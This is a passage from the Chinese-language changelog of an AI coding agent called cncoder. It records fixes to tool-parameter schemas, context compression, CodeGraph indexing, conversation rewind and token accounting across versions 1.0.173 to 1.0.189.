**修复 6 个工具 Schema required 置空**（executor 端已有参数提取函数做真正的必填校验）：

- grep_search: `required=["pattern"]` → `[]`（模型常传 query/search）
- search_files/search_content/web_search: 同上
- move_file/copy_file: `required=["source", "destination"]` → `[]`

**http_request SSRF 放行 localhost**：resolve_and_check_ssrf 新增 allow_loopback 参数，http_request 传 true 允许 localhost/127.0.0.1/::1（用于本地 API 测试），web_fetch 仍保持严格 SSRF 防护。

## [CLI/GUI 1.0.189] - 2026-09-01

### 工具调用健壮性全面修复（根因诊断 + 兼容层加固）

基于 17 点后会话日志（57 次工具失败）的系统诊断，修复当前代码中仍存在的 schema/executor 不一致和模型参数误传问题。

**诊断结论**（分析 57 次失败事件）：

- 26 次为旧版本遗留（edit_file 用 old_string/new_string 别名、multi_file_edit 缺 required 等，v1.0.184-188 已修）
- 12 次为模型 hallucination（不存在的文件、目录当文件、end_line < start_line）
- 2 次 MCP Playwright 超时（目标 URL localhost:8000 未启动）
- **当前代码仍有 2 个真正需要修的 bug**：
- **multi_edit 外层 file 参数强制 required**：schema 中 `required: ["file", "edits"]` 要求外层必须有 file，但模型经常把 multi_edit 当 multi_file_edit 用，在 edits 每项里放 file_path 而忘了外层 file，导致 schema 校验层直接 dur=0 拒绝（session 中 event[6115]/[6120]/[6125]/[6483]/[6511]/[6644] 共 6 次）。修复：schema required 改为 `["edits"]`，executor 先取外层 `file`/`file_path`，缺失则从 `edits[0].file_path` 推断，都没有才报错。同时 executor 接受 `file`/`file_path` 别名。（[registry.rs](file:///e:/develop/cncoder/crates/cncoder-tools/src/registry.rs#L605-L645) / [executor.rs](file:///e:/develop/cncoder/crates/cncoder-tools/src/executor.rs#L5055-L5093)）
- **git_diff schema 与 executor 参数名完全对不上**：schema 只定义了 `staged: boolean`，但 executor 取的是 `args: string`（模型根本没传）。executor 把空字符串传给 `git diff ""` 虽然通常不会报错，但 staged 开关完全被忽略，额外 args 也无法传递。修复：schema 同时定义 `staged` + `args` + `intent`（容忍模型多传 intent），executor 正确处理 staged（加 `--staged` 开关）和额外 args（按空格分割追加）。

### 工程质量提升

- **全量 session 日志工具失败根因分类**：确认 39 次 dur=0 失败中，真正由 schema 校验拦截的只有 multi_edit（file required）这一类；其余都是旧版本调用或模型 hallucination。模型多传 `intent` 字段在所有未显式设 `additionalProperties: false` 的 schema 中都被 JSON Schema 默认规则容忍。
- **所有 edit 类工具参数别名已全覆盖**：edit_file、multi_edit、multi_file_edit 均支持 old_str/old_string、new_str/new_string、file_path/path 级联 fallback，required 仅保留 edits（multi_edit/multi_file_edit）或置空（edit_file）。

## [CLI/GUI 1.0.188] - 2026-08-31

### 双重总结修复 + 工具参数别名补全

- **Goal Gate 规则 4 区分强/弱完成信号**（修复任务完成后输出两次总结）：模型已显式生成 `<summary-start>`/`## 任务完成`/`## 总结` 等强总结标签时，无论 task_tree 状态如何，直接放行 Completed，不再强制注入续写提示让模型再生成第二次总结。此前统一做 task_tree 二次检查，只要任务树有未完成子项就判 NeedsMoreWork，导致模型连续多次输出几乎相同的总结。（[agent.rs](file:///e:/develop/cncoder/crates/cncoder-core/src/agent.rs#L11966-L12007)）
- **multi_edit schema required 置空 + 参数别名补全**：此前 registry 中 `required: ["old_text", "new_text"]` 强制主参数名，executor 只认 `old_text`/`new_text`，模型一旦用 `old_str`/`old_string`/`new_str`/`new_string`（与 multi_file_edit 的字段名混用）就会在 schema 校验层被拒（duration_ms=0），连续失败触发"已自动停止推理"。现 registry 加全 6 个别名 property，required 置空，executor 加 `.or_else(|| edit.get("old_str")).or_else(|| edit.get("old_string"))` 级联 fallback。（[registry.rs](file:///e:/develop/cncoder/crates/cncoder-tools/src/registry.rs#L605-L639) / [executor.rs](file:///e:/develop/cncoder/crates/cncoder-tools/src/executor.rs#L5105-L5126)）
- **multi_file_edit description 改为可选**：schema 顶层 required 从 `["description", "edits"]` 改为 `["edits"]`，executor 用 `get_string_arg(...).unwrap_or("multi_file_edit 事务")` 给默认值，避免模型不传 description 时被 schema 校验拒绝。

## [CLI/GUI 1.0.187] - 2026-08-31

### 回退到本轮会话之前状态

- **输入框左侧新增回退按钮**（↺ 图标）：点击后弹出确认警告弹窗（"你确定要放弃本轮之后的所有变动，回退到本轮聊天之前的状态吗？"），确认后同时撤销最近一次检查点之后的所有文件修改（通过 git checkout 恢复）和截断对话历史（删除本轮及之后的所有消息）。（[ChatPanel.tsx](file:///e:/develop/cncoder/gui/src/components/ChatPanel.tsx#L4407-L4421)）
- **后端 rewind_last_checkpoint 升级**：此前只回滚文件、不截断对话（前端调用后只恢复文件，聊天记录没变，体验上像"没实现"）；现新增 `session_id` 参数，参考 `rewind_to_round` 的截断逻辑，用检查点快照中的可见消息数 - 1 计算截断点，同时同步内存中的 messages 和 events，确保 UI 与后端状态一致。（[lib.rs](file:///e:/develop/cncoder/gui/src-tauri/src/lib.rs#L10002-L10099)）
- **全链路已就绪，前端缺失是之前的"没实现"根因**：后端 checkpoint/rewind 体系（CheckpointManager、git 快照、rewind_to_round、轮次检查点注册表）已在之前的版本中实现并注册到 Tauri command 层，但前端没有任何 UI 入口调用，导致回退功能看起来"不存在"。本次补齐前端按钮 + 确认弹窗后才形成完整闭环。

## [CLI/GUI 1.0.186] - 2026-09-01

### CodeGraph 同步时机 + 使用率优化

- **CodeGraph 引导文本精简（55 行 → 20 行）**：此前系统提示中的 CodeGraph 引导长达 55 行，包含 19 个工具的详细速查表和 11 个低频场景映射，模型需要压缩后才能理解核心指令，严重降低遵循意愿。现精简为"强制规则（CodeGraph 是地图，禁止跳过）+ 5 步核心流程 + 5 个高频场景映射 + 与传统工具配合"，删掉所有低频工具详解（hierarchy/dead_code/uncovered/arch_diff/circular 等只在速查中提及），让模型一眼看到核心规则。（[context.rs](file:///e:/develop/cncoder/crates/cncoder-core/src/context.rs)）
- **工具后主动触发 CodeGraph index_files**：edit_file / write_file / multi_file_edit / syntax_aware_edit / apply_patch 这 5 个文件修改工具，成功写盘后立即通过 `spawn_blocking` 异步调用 `CodeGraph::index_files` 增量索引被修改的文件。与运行时文件系统 watcher（1s 轮询）形成双保险——主动触发确保 Agent 自己的修改最快进入索引，watcher 作为兜底覆盖外部修改。（[executor.rs](file:///e:/develop/cncoder/crates/cncoder-tools/src/executor.rs) / [patch.rs](file:///e:/develop/cncoder/crates/cncoder-tools/src/patch.rs)）
- **poll_ms 轮询间隔修复**：`start_codegraph_auto_sync` 此前用 `auto_codegraph_index_timeout_secs * 250` 计算 watcher 轮询间隔（如 10 秒超时得到 2500ms），与实际轮询需求无关；改为固定 1000ms，确保文件系统事件在 1 秒内被检测到。（[agent.rs](file:///e:/develop/cncoder/crates/cncoder-core/src/agent.rs)）
- **同步时机明确化**（此前提 PR 已合入）：首次打开项目文件夹 → GUI 后台全量索引（唯一入口，已存在 db 时静默跳过）；文件修改后 → 工具主动索引 + watcher 兜底；Agent 会话启动 → `run_blocking_codegraph_index` 已存在索引时直接跳过，不重复 sync。（[agent.rs](file:///e:/develop/cncoder/crates/cncoder-core/src/agent.rs) / [lib.rs](file:///e:/develop/cncoder/gui/src-tauri/src/lib.rs)）

## [CLI/GUI 1.0.185] - 2026-08-31

### 交互/稳定修复

- **右键菜单「停止生成」恢复 + Ctrl+Shift+S 全局快捷键**：此前右键菜单因 `agent.isRunning && session.id === activeSessionId` 条件过严（仅活动会话显示）被移除；现放宽为 `agent.isRunning` 只要会话有运行中的 agent 即显示。同时新增全局 Ctrl+Shift+S / Cmd+Shift+S 快捷键（阻止浏览器默认"另存为"），随时一键停止当前任务。（[ChatPanel.tsx](file:///e:/develop/cncoder/gui/src/components/ChatPanel.tsx)）
- **提供商编辑下拉框禁用修复**：大模型提供商编辑对话框内，提供商类型 `<select>` 被 `disabled={editingProvider !== null}` 锁住，编辑时无法切换提供商类型；移除该属性恢复可交互。（[Settings.tsx](file:///e:/develop/cncoder/gui/src/components/Settings.tsx)）
- **思考过程 Markdown 渲染**：`ReasoningBlock` 组件此前使用纯文本输出思考内容，模型的 Markdown 格式（代码块、列表、加粗等）无法渲染导致可读性差；现使用 `MarkdownRenderer content={block} preprocess` 渲染，支持代码高亮与格式化。（[ChatPanel.tsx](file:///e:/develop/cncoder/gui/src/components/ChatPanel.tsx)）

### Agent / 工具协议修复

- **InvalidTool UI 事件补发 + 死循环拦截**：模型返回不存在的工具名时，agent 内部会生成 tool_result 反馈并直接 transition_to(BuildingPrompt) 开始下一轮推理，但**从未给 UI 发送 ToolCallStarted/Finished 事件**，导致 UI 永远卡在 `has_tool_calls=true` 等待中，而 agent 已在新循环里——形成 UI 与 Agent 状态严重脱节。现对每个无效工具调用补发 ToolCallStarted + ToolCallFinished(success=false)，UI 正确渲染"工具不存在"卡片；同时新增 `all_invalid_tool_runs` 计数器，连续 ≥2 次全无效时注入包含可用工具列表的强纠正提示，连续 ≥3 次触发 Warning 事件并注入最终纠正，彻底阻断"has_tool_calls=true 但空转重试"死循环（之前 session_202608302350338400000.json 中 iteration 55-67 全轮空转即是此 bug）。（[agent.rs](file:///e:/develop/cncoder/crates/cncoder-core/src/agent.rs)）
- **multi_file_edit 别名参数兼容**：schema `edits` 子项的 `required` 强制 `old_str`/`new_str`，模型使用 `old_string`/`new_string` 别名时被参数校验层直接拒绝（duration_ms=0）；`required` 置空 + executor 添加 `old_str`/`old_string`、`new_str`/`new_string`、`file_path`/`path` 别名回退即可命中。（[registry.rs](file:///e:/develop/cncoder/crates/cncoder-tools/src/registry.rs) / [executor.rs](file:///e:/develop/cncoder/crates/cncoder-tools/src/executor.rs)）

## [CLI/GUI 1.0.184] - 2026-08-31

### 交互/稳定修复

- **思考过程整轮折叠**：取消"单段思考按长度单独折叠"，改为在完整思考过程结束后对整轮折叠为单一预览块；折叠时保留字符数由「设置 → 外观 → 思考折叠预览字符数」控制（流式期间仍展开，超长完成态才整轮折叠，可点击展开/收起）。（[ChatPanel.tsx](file:///e:/develop/cncoder/gui/src/components/ChatPanel.tsx)）
- **隐藏「消息历史修复」提示**：agent 对不配对的 tool_calls 补占位 tool_result 属后台自愈，不再作为可见 Warning 推给聊天窗，仅保留日志。（[agent.rs](file:///e:/develop/cncoder/crates/cncoder-core/src/agent.rs)）
- **CodeGraph 使用引导无条件注入**：此前仓库符号地图为空时会把"优先使用 codegraph 工具"的引导整体丢弃，模型随退回 grep/read_file 而从不调用 codegraph；现即便地图为空也注入引导（并注明索引起步中可稍后重查）。（[agent.rs](file:///e:/develop/cncoder/crates/cncoder-core/src/agent.rs)）
- **edit_file 参数校验修复**：模型用 `old_string`/`new_string` 别名调用 edit_file 时，因 schema `required` 强制 `old_str`/`new_str` 被参数校验层直接拒绝（多次编辑失败根因）；`required` 置空，executor 端别名回退即可命中。（[registry.rs](file:///e:/develop/cncoder/crates/cncoder-tools/src/registry.rs)）
- **「符号索引已刷新」toast 显示 undefined 修复**：任务启动自动索引 emit 只带 `{op,summary}`，前端却读 `files/nodes` 导致乱码；现后端同时携带计数，前端优先展示实际摘要文本。（[lib.rs](file:///e:/develop/cncoder/gui/src-tauri/src/lib.rs) / [useRepoMapInvalidation.ts](file:///e:/develop/cncoder/gui/src/hooks/useRepoMapInvalidation.ts)）

## [CLI/GUI 1.0.183] - 2026-08-30

### 媒体/二进制与 reasoning 处理补全（借鉴 MiMo stripNonEssential + jcode content_char_count）

**背景**：v1.0.182 完成了压缩管线的分级/压力/摘要精细化，但对比 MiMo `stripNonEssential` 和 jcode `content_char_count` 发现还有 3 个缺口未处理。

#### 增强 1：estimate_messages_tokens 补 Image blocks 固定 token 成本

- 原 `estimate_messages_tokens` 用 `as_text()` 取纯文本 → 多模态 `MessageContent::Blocks` 里的 `ContentBlock::Image` 被完全忽略 → 图片 token 100% 低估
- 修复：检查 `MessageContent::Blocks` 变体，对每个 `ContentBlock::Image` 加 `IMAGE_TOKEN_COST (1600)` 固定成本
- 直接效果：多模态场景下压缩触发时机更准确，不会等实际 payload 超限时才被 `emergency_strip_large_images` 兜底救场
- 借鉴：jcode `content_char_count` 对 Image 固定收 `IMAGE_TOKEN_COST * 4` 字符

#### 增强 2：snip_compact_if_needed pressure ≥ 2 时 strip reasoning_content

- 原 reasoning_content 只在 token 估算时计入 → 但压缩管线从不剥离 → 历史思考块累积占用宝贵上下文窗口（长任务里 reasoning 能产 10k+ token）
- 修复：pressure ≥ 2（≥ 70% 使用率）时，自动剥离所有 assistant 消息的 `reasoning_content`（设为 None）
- reasoning/thinking 是模型内部思考过程，对后续任务几乎无信息价值，但占用量大
- 借鉴：MiMo-Code `stripNonEssential`（prune.ts level ≥ 2 时剥离 reasoning blocks）

#### 增强 3：snip_compact_if_needed PRUNE_MINIMUM_SAVED_CHARS 剪枝收益阈值

- 新增常量 `PRUNE_MINIMUM_SAVED_CHARS = 1_500`，当 middle_msgs 为空时提前 return
- 避免无意义的空裁剪调用
- 借鉴：MiMo-Code `PRUNE_MINIMUM = 20_000`

#### 关于 audio/video

当前 `ContentBlock` 只有 Text / Image / ToolUse / ToolResult，架构本身不支持音频/视频嵌入。未来如需支持，直接加 ContentBlock 变体 + `isMedia`（mime startsWith "image/" || "audio/" || "video/"）检测即可，无需改动压缩管线。

## [CLI/GUI 1.0.182] - 2026-08-30

### 上下文压缩精细化（深度借鉴 jcode + MiMo-Code）

**背景**：原压缩只有简单截断（瞬间完成），对比 jcode/MiMo-Code 的"花 2 分钟做 LLM 摘要"发现压缩规则粗糙、缺乏分级策略。本次从两个参考项目系统性借鉴了 8+ 个精细规则。

#### Phase 1：微压缩分级策略（借鉴 jcode + MiMo-Code）

原逻辑：`len > 12000 → 截断前 12000 + "工具输出已截断"`

新逻辑（4 级保真度分级）：

- 0 级：结构化输出（read_file/log/diff/search 等含 META 标记）→ **永不压缩**
- 1 级：< 2KB 短输出 → **完全跳过**，零开销
- 2 级：2KB - 12KB 中等输出 → **软裁剪**（借鉴 MiMo SOFT_TRIM），保留头 1536 + 尾 1536 字符，中间插入"[中间 N 字符已省略]"标记
- 3 级：> 12KB 长输出 → **硬截断**（借鉴 jcode `emergency_truncated_tool_result`），保留 max/2 头 + max/4 尾，标记"[紧急压缩被截断]"

新增辅助函数 `tail_str_boundary`（借鉴 jcode）——安全从尾部截取字符串，不切坏 UTF-8 多字节字符。

#### Phase 2：Prune 压力分级 + 工具级保护（借鉴 MiMo-Code overflow.ts + prune.ts）

**pressureLevel 升级为 4 级**（借鉴 MiMo overflow.ts contextPressureLevel）：

- pressure 0（<50% 使用率）：**完全不裁剪**，快速 return
- pressure 1（50-70%）：轻度裁剪，保留更多中间消息
- pressure 2（70-85%）：中度裁剪，积极压缩 user/assistant/tool 历史
- pressure 3（>85%）：紧急裁剪，只保留最精简信息

每级有独立的 user/assistant/tool 字符截断预算，pressure 越高裁剪越积极。

**PRUNE_PROTECTED_TOOLS 工具级保护列表**（借鉴 MiMo prune.ts）：skill、CodeGraph 全部查询工具（search/callers/impact/island/cycle 等）、run_command、file_index、list_directory、search_in_files 等关键工具结果**永不被裁剪**。通过 tool_call_id → tool_name 映射表识别来源工具后直接跳过。

**truncateVerbatimUserMsg 风格 user 消息截断**（借鉴 MiMo checkpoint.ts）：从 head-only 截断改为**头尾保留**（60% 头部 + 30% 尾部 + 中间省略标记），保留用户意图和结尾关键细节。

#### Phase 3+4：LLM 摘要模板精细化（借鉴 jcode 五段式 + MiMo-Code tail-digest）

**jcode 五段式结构化摘要**：Context（背景）/ What we did（已完成）/ Current state（当前状态）/ User preferences（用户偏好）分节输出。

**MiMo tail-digest 尾部活动列表**：最近 20 次工具调用摘要，每行格式 `工具名(key=value, ...) → 结果概要`，参数值截断到 80 字符、整行最多 240 字符，失败工具显示 `→ error:`、被中断工具显示 `→ interrupted`。

**改动文件**：[context.rs](file://e:/develop/cncoder/crates/cncoder-core/src/context.rs)（cncoder-core crate 唯一修改文件）  
**验证**：cargo check ✅ | cargo build --release ✅（8m38s）| 90 个 context 单元测试 ✅

## [CLI/GUI 1.0.178] - 2026-08-30

### R38/R39/R40 三大严重问题修复

- **R38 CodeGraph 并发锁冲突修复（codegraph_search 偶发失败）**：会话启动的后台全量索引、运行时自动监听同步线程、agent 工具查询可能并发访问同一 SQLite 文件；虽有 WAL + busy_timeout，长事务（全量索引）仍会令其他连接报 "database is locked" → 工具失败 → LLM 误判"索引损坏"转而 grep 遍历。修复：[facade.rs](file://e:/develop/cncoder/crates/cncoder-codegraph/src/facade.rs) 新增进程级 `CODEGRAPH_WRITE_LOCK` 串行化 index_all/sync/index_files；[codegraph\_tools.rs](file://e:/develop/cncoder/crates/cncoder-tools/src/codegraph_tools.rs) `open_codegraph` 对锁冲突错误最多重试 3 次（间隔 800ms）。
- **R38 索引过期提示轰炸修复**：CodeGraph 运行时自动同步已保证"代码一改索引即更新"，"检测到项目文件变更，符号索引可能已过期"的 toast 已无意义且在 agent 编辑文件时反复弹出。修复：[useRepoMapInvalidation.ts](file://e:/develop/cncoder/gui/src/hooks/useRepoMapInvalidation.ts) 不再弹提示，仅静默记录。
- **R39 连续 3 次压缩丢任务目标修复（保留段有界化）**：LLM 压缩保留的"最近 20 条"是完整克隆，read_file 等结构化输出受 microcompact skip_markers 保护不压缩，单条可达数万 token；压缩后估算 token 仍超 80% 阈值 → 立即再触发压缩 → 1 分钟内连续 3 次后被强制截断（用户实测 16:21/16:22 三连压后 LLM 丢失任务目标）。修复一：[context.rs](file://e:/develop/cncoder/crates/cncoder-core/src/context.rs) 保留段内非关键状态消息截断到 2000 字符（头部 3/4 + 尾部 1/4），todo/计划/任务树完整保留；修复二：[agent.rs](file://e:/develop/cncoder/crates/cncoder-core/src/agent.rs) 强制截断分支此前提前 return 不注入任何任务目标与摘要（丢目标直接原因），现与正常压缩路径一致注入"原始任务目标 + 压缩摘要 + 系统进度摘要"强制续行消息 + 3 次压缩容忍。
- **R40 中断总结** **`<summary-start>`** **标记泄露修复**：中断时后端发 `<interrupt-start>` 总结，前端 done 分支的注入条件只检查 `<summary-start>` 前缀，会给中断总结再前置 `<summary-start>\n`，被 `splitSummaryContent` 切入 leadIn 后渲染时裸露显示。修复：[chatTransformers.ts](file://e:/develop/cncoder/gui/src/utils/chatTransformers.ts) 两处注入点跳过 `<interrupt-start>` 前缀；[ChatPanel.tsx](file://e:/develop/cncoder/gui/src/components/ChatPanel.tsx) leadIn 渲染补 `stripSummaryMarkers` 双保险；新增 R40 回归测试。

## [CLI/GUI 1.0.177] - 2026-08-30

### 加强 CodeGraph 充分使用

- **自动初始化 + 自动同步（核心）**：[agent.rs](file://e:/develop/cncoder/crates/cncoder-core/src/agent.rs) 新增 `AgentLoopConfig.auto_codegraph_index`（默认开启）与 `auto_codegraph_index_timeout_secs`。会话开始时 `ensure_codegraph_indexed()` 在独立线程自动 `init + 全量索引`（首次）或增量 `sync`（此后，基于内容哈希极快），让仓库符号地图 / 自动 RAG / 全部 `codegraph_*` 工具开箱即用，不再要求模型手动先调 `codegraph_init`。主线程用 `recv_timeout` 限时等待避免大项目卡死启动，超时则后台继续构建。
- **系统提示补强**：[context.rs](file://e:/develop/cncoder/crates/cncoder-core/src/context.rs) 的「CodeGraph 代码图谱使用指南」速查表由 9 个补齐为全部 16 个工具，修正失效旧名 `codegraph_shortest_path` → 实际工具 `codegraph_find_path`；决策规则新增 `codegraph_impact`（影响半径）、`codegraph_trace`/`codegraph_find_path`（链路）、`test_affected`（增量测试）、`rename_symbol`/`extract_function`（重构）、`codegraph_circular`（循环依赖）等场景。
- **仓库地图文案升级**：[agent.rs](file://e:/develop/cncoder/crates/cncoder-core/src/agent.rs) 的 repo map 注入消息改为分类罗列全部 `codegraph_*` 工具并注明"会话已自动索引/同步"，强化"先定位再 read_file"的约束。
- **运行时文件监听自动增量同步（本版本新增强化）**：[facade.rs](file://e:/develop/cncoder/crates/cncoder-codegraph/src/facade.rs) 新增 `spawn_auto_sync_watcher` 与 `AutoSyncHandle`；[agent.rs](file://e:/develop/cncoder/crates/cncoder-core/src/agent.rs) 会话就绪后持有句柄，后台线程用 `FileWatcher`（notify）监听源文件变更，达到去抖时间后自动增量 `sync()`（内容哈希去重），实现"代码一改索引即更新"，会话结束 drop 自动停止，无需手动 `codegraph_sync`。
- **新增未测试函数检测** `codegraph_uncovered`：[facade.rs](file://e:/develop/cncoder/crates/cncoder-codegraph/src/facade.rs) 遍历所有 function/method 业务节点，找出未被测试文件内符号调用/引用的函数，评估覆盖盲区与高风险代码。
- **新增架构报告工具** `codegraph_report`：[facade.rs](file://e:/develop/cncoder/crates/cncoder-codegraph/src/facade.rs) 汇总核心模块、臃肿模块、循环依赖、未测试函数，输出 markdown 架构报告，辅助快速理解代码库与发现坏味道。
- **新增 git 架构漂移对比** `codegraph_arch_diff`：[facade.rs](file://e:/develop/cncoder/crates/cncoder-codegraph/src/facade.rs) 通过 `git diff --name-status` 取 base..head 增/改/删文件，结合图谱依赖分析输出架构漂移与新增循环依赖风险，用于 PR 评审。
- **修复编译警告**：[context.rs](file://e:/develop/cncoder/crates/cncoder-core/src/context.rs) `apply_tool_result_budget` 参数 `&mut Vec<ChatMessage>` → `&mut [ChatMessage]`，消除 clippy `ptr_arg` 警告。

## [CLI/GUI 1.0.176] - 2026-08-30

### R35 修复：microcompact 启发式压缩导致 LLM 反复重读文件 / edit_file 失败

**根因**：`microcompact_tool_output` 原先按行数做启发式分策略压缩——

- 策略1 用裸关键词（"匹配"/"match"/"found"）判定搜索结果并压缩，任何含这些词的普通命令输出（如测试日志"考场密码匹配"）都会被误判成搜索结果显示"[微压缩: N 行 → N 行]"
- 策略2 对命令输出只保留尾部 N 行，显示"[前 N 行已省略]"
- 更关键：read_file 经 `optimize_tool_result_content` 优化后，`[FILE_READ_META:]` 被重写为 `[META:]` 形式，而跳过标记列表不含 `[META:`，导致 read_file 输出漏出保护，同样被压缩成几行

模型收到残缺/被标"已压缩"的文件内容后误判"文件被压缩"，于是反复按行/按匹配重读同一文件；又因看不到精确行内容，edit_file 的 old_str 对不上而多次失败。

**修复**：

- **删除**策略1（search 只留匹配行）和策略2（命令只留尾部）两类启发式按行压缩，统一改为"结构化输出永不压缩 + 其余内容 12000 字符上限截断"兜底，逻辑单一、不再误分类
- `TOOL_OUTPUT_SKIP_MARKERS` 补充 `"[META:"`（覆盖 optimize 后重写的 read_file 元信息）与 `"[FILE_SEARCH_META"`（search 结果属结构化输出），确保 read_file / search 输出完整保留
- 新增回归测试：optimize 后 `[META:` 的 read_file 输出、带 `[FILE_SEARCH_META` 的搜索结果、含"匹配"关键词的普通命令输出均不被压缩；命令输出仅超 12000 字符才截断

### R36 严重修复：工具参数含中文 JSON 被截断时 try_fix_truncated_json panic

**现象**：Agent 调用 read_file（参数 `intent:"读取Paper模型"` 等含中文）后崩溃，日志：`Agent 运行失败: 内部错误: Agent 运行时发生 panic: start byte index 72 is not a char boundary; it is inside '范' (bytes 71..74 of string)`。

**根因**：`try_fix_truncated_json` 从后往前修复截断的工具调用 JSON 时，按**字节**回退（`for end in (1..=bytes.len()).rev()`），再执行 `&trimmed[..end]` 切片。当参数含多字节 UTF-8 中文/emoji 时，`end` 会落在某个中文字符中间，`&s[..end]` 直接 panic。**与上下文长度/Ctx 计算无关**（压缩刚做过、远未超限），是纯粹的字节-字符边界错误。

**修复**：[agent.rs](file://e:/develop/cncoder/crates/cncoder-core/src/agent.rs) 改为用 `floor_char_boundary(end - 1)` 逐**字符**回退，确保切片始终落在合法字符边界。新增回归测试（含中文参数 JSON 回退不 panic + 纯 ASCII 修复逻辑不被破坏）。

### R36 修复："回退到本轮聊天之前"按钮未完全实现（对话历史不截断）

**现象**：点击用户消息左侧的回退按钮，文件被回滚了，但对话历史一条都删不掉，且可能误删后续轮次。

**根因**：`rewind_to_round` 用 `round_info.message_count - 1` 截断会话消息。但 `message_count` 是 **Agent 内部完整消息数**（含系统提示 + CodeGraph/repo_map/记忆等注入的 system 消息），远大于 GUI 会话真正持久化的 user/assistant/tool 消息数。截断点 ≥ 会话消息总数，`Vec::truncate` 什么都不做 → 对话记录始终不减少。

**修复**：[lib.rs](file://e:/develop/cncoder/gui/src-tauri/src/lib.rs) 改为：读取该轮检查点的 `conversation_snapshot`，统计其中\*\*非 system（会话可见）\*\*消息数，再减 1 去掉本轮用户消息本身，得到正确的回退截断点（并 clamp 到会话消息总数）。

### 改进：任务进度条边框调暗

任务进度条上下的两条横线从 `border-border/40` 调暗为 `border-border`，与输入框四周的线条颜色一致。

## [CLI/GUI 1.0.175] - 2026-08-30

### R30 严重修复：GUI 恢复会话时所有消息时间戳重置为"打开时间"

**根因**：两层问题叠加

- 数据层：`ChatMessage` 结构体缺失 `timestamp_secs` 字段，消息创建时不记录真实创建时间
- 展示层：`map_session_messages` 硬编码所有消息共享 `data.updated_at`（会话最后更新时间），导致 GUI 恢复任何旧会话时每条消息时间都变成当前打开时间

**修复**：

- `ChatMessage` 新增 `timestamp_secs: Option<u64>` 字段，所有构造器（user/system/assistant/tool/assistant_with_tools 等）自动写入 `chrono::Utc::now().timestamp() as u64`
- `map_session_messages` 改为优先读取每条消息独立 `timestamp_secs`，旧会话无该字段时用 `Utc::now() + idx*5s` 兜底，保证消息间有合理先后顺序
- 全仓库 12 处 ChatMessage 字面量初始化补全 `timestamp_secs` 字段

### R31 严重修复：read_file 输出被 microcompact 灾难性截断导致 LLM 重复读取

**根因**：`microcompact_tool_output` 策略 2 对所有 tool 输出一刀切——超过 100 行就只保留最后 30 行。500 行完整文件被砍成最后 30 行，LLM 收到残缺内容后判断"文件被压缩了"，然后反复发起 read_file 重新读取。

**修复**：在 `microcompact_tool_output` 函数入口新增结构化工具输出跳过检测（skip_markers），识别 `[FILE_READ_META:`、`[FILE_INDEX`、`[DIR_LISTING`、`[PATCH_RESULT`、`[GIT_DIFF`、`[SYMBOL_GRAPH`、`[CALL_GRAPH` 等标记，带这些标记的工具输出直接跳过微压缩，保持完整。

### CodeGraph 强制优先级升级

将系统提示中的 CodeGraph 指南从"可选参考"升级为强制优先级规则：

- 决策流程：先 `codegraph_explore` → 再 `codegraph_search` → 再 `codegraph_callers/callees` → 最后才 `read_file`
- 禁止行为：看到函数名就直接 read_file 打开文件瞎找；不查 callers 就改函数签名
- 新增工具速查表和场景对照表

### 改进：CLI 可信沙箱启动确认 + 环境信息权威注入

- CLI 启动时交互式终端无条件弹"可信沙箱启动确认"，展示操作系统、绝对工作目录、沙箱完全权限
- 系统提示新增权威环境信息块（`=== 环境信息（权威，禁止臆造路径）===`），明令禁止杜撰 `/Users/xxx` 等非本机路径
- 修复模型凭空捏造 `~/.local/...` 路径导致沙箱拦截的问题

## [CLI/GUI 1.0.174] - 2026-08-30

### 严重修复：上下文压缩后仍可能"立即结束任务并输出与任务无关的旧总结"

> 触发场景：GUI 长会话自动压缩后（接近 Token 上限），Agent 立即结束任务并输出一段"几个小时前用 CLI 修改 readme 任务"的旧总结，与当前进行的任务完全无关。排除了"压缩过度/信息丢失"的直觉猜测，定位到真正的根因是 **`compacted_summary`** **残留旧任务摘要**，而非压缩本身丢信息。

根因有两点：

1. **旧摘要跨任务/跨会话残留**。`ContextManager.compacted_summary` 会跨压缩、并可经会话持久化（from_parts/to_parts）恢复带入新任务。GUI 复用一个恢复会话时，它里面装的还是数小时前某次任务的摘要。
2. **压缩降级时误用旧摘要**。本次压缩若 LLM 摘要调用失败/降级、未产出新摘要，强制续行提醒会**无条件回退读取这个残留旧摘要**，把它当作"压缩前进展"嵌入上下文，模型于是照它输出无关的旧总结。

修复（[context.rs](file:///e:/develop/cncoder/crates/cncoder-core/src/context.rs) / [agent.rs](file:///e:/develop/cncoder/crates/cncoder-core/src/agent.rs)）：

- **每个新任务入口清空残留压缩摘要**：`run()`/`run_single()` 开头调用新增的 `ContextManager::clear_compaction_state()`，杜绝会话恢复带入的旧摘要泄漏。
- **强制续行提醒只用"本次压缩"的新摘要**：`compacted_summary` 现在只可能来源于本次压缩 —— LLM 摘要成功写入新摘要、LLM 降级规则压缩也写入新摘要、无对话消息则显式置 `None`。三者都不可能再返回旧任务的摘要（此前无条件读取该字段）。
- **`compact_with_llm`** **读取真实对话消息**：修复此前读取仅含系统提示词的 `builder.messages`、导致 LLM 摘要因"看不到对话"直接返回 `Ok(false)`、进而用残缺消息覆盖真实历史、让模型失去任务目标的问题。
- 保留并强化既有的任务目标注入、压缩容忍计数（压缩后 3 次额外续行机会）、few-shot 剥离等机制。

## [CLI/GUI 1.0.173] - 2026-08-30

### CLI 增强：最大迭代次数默认提高到 200 / 读取共享配置

CLI 的最大迭代次数原先硬编码默认 50，复杂任务容易过早中止。修复：`--max-iterations` 改为可选参数，未显式指定时优先读取 GUI/CLI 共享配置的 `agent.max_iterations`（用户自定义更高值时采用）；仍为默认值（50）或未配置时，CLI 回落到 200，避免长任务提前结束。[main.rs](file:///e:/develop/cncoder/crates/cncoder-cli/src/main.rs)

### CLI 修复：任务完成后 Token 统计严重不准确

CLI 交互模式的 Token 统计此前依赖字符数估算（`chars.len()/4`），与实际计费偏差大。修复：

- **捕获真实 API usage**。`infer_stream` 在流式消费过程中捕获末块的 `usage`，写入 `last_inference_usage`，由 `run_single` 累加到 `total_input_tokens` / `total_output_tokens`（此前恒为 0）[agent.rs](file:///e:/develop/cncoder/crates/cncoder-core/src/agent.rs)
- **`/cost`** **与** **`[AgentLoop]`** **统计改为按输入/输出精确累加**，不再把 totals 单值错误塞入 prompt_tokens [main.rs](file:///e:/develop/cncoder/crates/cncoder-cli/src/main.rs)
- **耗时显示单位由 ms 改为秒（保留 1 位小数）**，覆盖 `[AgentLoop]`、`[工具结果]`、工具执行等所有耗时展示点

### CLI 增强：工具调用输出

